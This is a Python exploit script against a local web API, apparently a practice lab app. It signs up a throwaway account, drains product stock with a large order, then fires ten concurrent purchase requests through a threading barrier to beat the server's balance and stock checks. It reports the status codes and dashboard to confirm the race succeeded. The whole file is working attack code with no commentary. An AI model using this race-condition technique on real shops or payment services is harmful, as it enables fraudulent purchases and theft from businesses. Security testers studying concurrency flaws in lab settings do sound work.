import json, random, threading, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
def req(path, method="GET", body=None, token=None, timeout=15):
    h = {"Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    data = None
    if body is not None: data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
email = f"racebuy{random.randint(100000,999999)}@teste.com"; number = str(11990000000 + random.randint(1000, 9999))
print("signup:", req("/identity/api/auth/signup", "POST", {"name": "racebuy", "email": email, "number": number, "password": "!123Qwerty"})[0])
tok = json.loads(req("/identity/api/auth/login", "POST", {"email": email, "password": "!123Qwerty"})[1])["token"]
print("drain:", req("/workshop/api/shop/orders", "POST", {"product_id": 1, "quantity": 9}, tok))
barrier = threading.Barrier(10); results = []
def worker(i):
    barrier.wait(); results.append(req("/workshop/api/shop/orders", "POST", {"product_id": 1, "quantity": 1}, tok))
threads = [threading.Thread(target=worker, args=(i,)) for i in range(10)]
for t in threads: t.start()
for t in threads: t.join()
print("status:", sorted(str(x[0]) for x in results))
print("dashboard:", req("/identity/api/v2/user/dashboard", token=tok))
